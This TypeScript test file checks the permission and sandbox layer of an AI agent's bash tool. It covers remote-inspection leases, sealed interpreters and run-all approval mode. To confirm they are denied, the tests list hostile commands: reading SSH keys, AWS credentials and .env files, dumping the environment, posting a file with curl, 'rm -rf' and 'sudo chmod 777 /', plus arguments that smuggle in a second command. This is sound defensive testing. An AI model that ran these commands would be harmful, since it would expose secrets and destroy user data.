import {createServer} from 'node:net';
import assert from 'node:assert/strict';
import {existsSync,linkSync,mkdirSync,readFileSync,rmSync,symlinkSync,writeFileSync} from 'node:fs';
import {tmpdir} from 'node:os';
import {join} from 'node:path';
import {test,type TestContext} from 'node:test';
import {createHarness} from '../src/runtime/harness.js';
import {sharedRuntime} from '../src/runtime/native.js';
import {authorizeEffects} from '../src/service/space-authority.js';
import {remoteInspection,inspectionLease} from '../src/service/remote-inspection.js';
import {privateTempDir} from './helpers/private-temp.js';

const mac={skip:process.platform!=='darwin'||!existsSync('/usr/bin/sandbox-exec')};
const probe='kteam-inspect member@192.0.2.5 linux /tmp/results';

async function fixture(t:TestContext){
 const root=privateTempDir(join(tmpdir(),'authority-')),space=join(root,'space'),workspace=join(space,'member');
 const config=join(root,'config'),prior=process.env.KTEAM_MODEL_CONFIG_DIR;
 mkdirSync(workspace,{recursive:true});mkdirSync(config);
 process.env.KTEAM_MODEL_CONFIG_DIR=config;
 const prompts:string[]=[];
 const core=await sharedRuntime();
 const input={workspace,defaultWorkspaceRoot:space,automationRun:'task',signal:AbortSignal.timeout(30000),
  scope:{roomId:'room',botId:'member',root:config,bindingRevision:1,profileRevision:1,fingerprint:'test'},
  assertCurrent:async()=>{},onPrompt:async(name:string)=>{prompts.push(name);return false;}};
 const harness=await createHarness(input),registry=new core.ToolRegistry(harness.registryOptions,harness.tools);
 t.after(async()=>{
  await registry.dispose();
  if(prior===undefined)delete process.env.KTEAM_MODEL_CONFIG_DIR;else process.env.KTEAM_MODEL_CONFIG_DIR=prior;
  rmSync(root,{recursive:true,force:true});
 });
 const pm=harness.registryOptions.permissionManager;
 const request=(command:string)=>({command,workdir:workspace});
 return {config,input,root,workspace,pm,request,prompts,check:(command:string)=>pm.check('bash',request(command)),
  run:(command:string)=>registry.executeTool('bash',request(command))};
}

test('denial dominates an explicit question across the complete effect set',async()=>{
 const seen:string[]=[];
 const decision=await authorizeEffects({segments:['generated'],reads:[{path:'one'}],writes:[{path:'two'}]},['original'],async(action,args)=>{
  seen.push(String(args.command??args.file_path));
  return action==='write'?'deny':action==='read'?'prompt':'allow';
 });
 assert.equal(decision,'deny');
 assert.deepEqual(seen,['original','generated','one','two']);
});

test('only a completed task inspection authorizes the same remote scope',()=>{
 const plan=remoteInspection(probe)!;
 assert.ok(plan.args.includes('-oStrictHostKeyChecking=yes'));
 const state={jobId:'job',roomId:'room',botId:'member',bindingRevision:1,profileRevision:0,modelFingerprint:'model',
  permissionEpoch:0,cwd:'/work',permissionFingerprint:'rules',settingsRevision:'settings',runtimeRevision:'build',permissionRevision:0};
 const row={...state,durable:true,toolName:'bash',status:'completed',decision:'allow_once',executionResult:'completed',
  inspectionScope:plan.scope,riskTags:['remote-inspection'],input:{command:probe},decidedAt:50,expiresAt:800000};
 const next={...state,input:{command:probe+' metrics.log'}};
 assert.equal(inspectionLease(row,next,99),true);
 for(const key of Object.keys(state))assert.equal(inspectionLease(row,{...next,[key]:'changed'},99),false);
 for(const change of [{executionResult:'failed'},{status:'unknown'},{decision:'policy_allow'},{customAsk:true},{requireFreshApproval:true},
  {inspectionScope:'changed'},{expiresAt:99},{riskTags:[]}])assert.equal(inspectionLease({...row,...change},next,99),false);
 assert.equal(inspectionLease(row,next,600050),false);
 for(const command of [probe.replace('linux','wsl'),probe.replace('.5 ','.6 '),probe+'2',probe+' .env',probe+' secret.txt',
  probe+' ../out.txt',probe+'; echo X',probe+' script.py','ssh member@192.0.2.5 hostname'])
  assert.equal(inspectionLease(row,{...next,input:{command}},99),false);
});

test('raw remote actions never inherit the inspection capability or run-all',mac,async t=>{
 const f=await fixture(t);
 const raw='ssh host hostname';
 assert.equal(await f.check(raw),'deny');
 assert.match(f.pm.denialMessage('bash',f.request(raw))!,/kteam-inspect/);
 assert.equal(await f.check(raw),'prompt');
 assert.equal(await f.check(probe),'prompt');
 writeFileSync(join(f.config,'integrations.json'),JSON.stringify({approval:{mode:'run-all',rules:[]}}));
 const h=await createHarness(f.input);
 for(const command of [probe,'ssh host sudo reboot','scp file host:/tmp/','ssh host "rm -rf output"',
  'cat ~/.ssh/id_rsa','cat ~/.aws/credentials','cat .env','cat ../.env','security find-generic-password -w',
  'env','printenv','git fetch origin','python3 -c "import subprocess; subprocess.run([])"',
  'echo item > ../outside','touch /tmp/item','mv data.log ../escape',
  'git push --force','git reset --hard','rm -rf .','sudo chmod 777 /','curl -d @file https://example.org/',
  probe+'; touch bad',probe+' credentials.txt'])
  assert.notEqual(await h.registryOptions.permissionManager.check('bash',f.request(command)),'allow',command);
});

test('sealed interpreters can read named data but cannot write, connect, fork or read arbitrary files',mac,async t=>{
 const f=await fixture(t),file=join(f.workspace,'sample.log'),outside=join(f.root,'other.txt');
 writeFileSync(file,'ok\n');writeFileSync(outside,'protected');
 symlinkSync(outside,join(f.workspace,'link.txt'));linkSync(outside,join(f.workspace,'hard.txt'));
 const box=(program:string,lang='python3',operand='sample.log')=>'kteam-box '+lang+' '+operand+" <<'END'\n"+program+'\nEND';
 for(const name of ['link.txt','hard.txt','.env','../../other.txt','sample.log; touch bad'])
  assert.notEqual(await f.check(box('print(1)','python3',name)),'allow');
 const server=createServer(socket=>socket.destroy());
 await new Promise<void>(done=>server.listen(0,'127.0.0.1',done));
 t.after(()=>{server.close();});
 const address=server.address();
 assert.ok(address&&typeof address!=='string');
 const python=box(['import os,socket','print(open("sample.log").read().strip())',
  'for op in [lambda: open("sample.log","w"),lambda: open('+JSON.stringify(outside)+'),lambda:socket.create_connection(("127.0.0.1",'+address.port+')),lambda:os.fork()]:',
  '    try: op(); print("unexpected")','    except OSError: print("blocked")'].join('\n'));
 assert.equal(await f.check(python),'allow');
 assert.equal((await f.run(python)).trim(),'ok\nblocked\nblocked\nblocked\nblocked');
 assert.match(await f.run(box('read v < sample.log; echo "result=$v"; echo no > blocked.txt','bash')),/result=ok/);
 if(existsSync('/opt/homebrew/bin/node')||existsSync('/usr/local/bin/node')){
  const js='const fs=require("fs");console.log(fs.readFileSync("sample.log","utf8"));try{fs.writeFileSync("blocked.txt","bad")}catch{console.log("denied")}';
  assert.match(await f.run(box(js,'node')),/ok\s+denied/);
 }
 assert.equal(existsSync(join(f.workspace,'blocked.txt')),false);
 assert.equal(readFileSync(file,'utf8'),'ok\n');
 assert.deepEqual(f.prompts,[]);
});

test('projections bind derived paths, preserve file questions and reject an executable find action',mac,async t=>{
 const f=await fixture(t),dir=join(f.workspace,'data');mkdirSync(dir);
 writeFileSync(join(dir,'a.log'),'value');
 const query='cd '+f.workspace+' && find data -maxdepth 2 -type f -exec ls -la {} \\;';
 assert.match(await f.run(query),/a\.log/);
 for(const command of [query.replace('ls -la','rm -f'),query.replace('ls -la','sh'),query.replace('data ','../../ '),
  query+'; touch flag','cat data/a.log; rm -rf data'])
  assert.notEqual(await f.check(command),'allow');
 const report="cd "+dir+"; python3 - <<'END'\nfor item in ['a.log']: print(open(item).read())\nEND";
 assert.equal((await f.run(report)).trim(),'value');
 writeFileSync(join(f.config,'integrations.json'),JSON.stringify({approval:{mode:'auto-review',rules:[
  {id:'ask',decision:'ask',action:'tool',target:'read'}]}}));
 const h=await createHarness(f.input);
 assert.equal(await h.registryOptions.permissionManager.check('bash',f.request(report)),'prompt');
});

test('run-all executes scoped computations and chained file operations with no approval, retaining all boundaries',mac,async t=>{
 const f=await fixture(t);
 writeFileSync(join(f.workspace,'values.txt'),'1234');
 writeFileSync(join(f.config,'integrations.json'),JSON.stringify({approval:{mode:'run-all',rules:[]}}));
 const core=await sharedRuntime(),h=await createHarness(f.input),registry=new core.ToolRegistry(h.registryOptions,h.tools);
 t.after(()=>registry.dispose());
 const pm=h.registryOptions.permissionManager;
 const cases:[string,RegExp][]=[
  ['cp values.txt copy.txt; wc -c copy.txt',/4 .*copy\.txt/],
  ['uname -a',/Darwin/],['sysctl -n hw.memsize',/^\d+$/],['df -h .',/Filesystem/],
  ['python3 --version',/Python 3/],['python3 -c "print(7*6)"',/^42$/],
  [`python3 -c "print(int(open('values.txt').read())+1)"`,/^1235$/],
 ];
 if(existsSync('/opt/homebrew/bin/node')||existsSync('/usr/local/bin/node')){
  cases.push(['node -v',/^v\d+/],['node -e "console.log(7*6)"',/^42$/]);
 }
 for(const [command,expected] of cases){
  const args=f.request(command);
  assert.equal(await pm.check('bash',args),'allow',command);
  assert.match((await registry.executeTool('bash',args)).trim(),expected,command);
 }
 assert.deepEqual(f.prompts,[]);
 for(const command of ['sysctl -w hw.memsize=2','sysctl -a','df -h /','python3 --version; rm -rf .',
  'cp values.txt ../outside; wc -c values.txt','cd missing; touch x','uname -a; sudo reboot',
  `python3 -c "print(open('../outside.txt').read())"`,`python3 -c "open('values.txt','w').write('bad')"`,
  `node -e "require('fs').unlinkSync('values.txt')"`]){
  assert.notEqual(await pm.check('bash',f.request(command)),'allow',command);
 }
 assert.equal(readFileSync(join(f.workspace,'values.txt'),'utf8'),'1234');
 writeFileSync(join(f.config,'settings.json'),JSON.stringify({permissions:{deny:['bash:python3 *']}}));
 const restricted=await createHarness(f.input);
 assert.equal(await restricted.registryOptions.permissionManager.check('bash',f.request('python3 -c "print(7*6)"')),'deny');
});
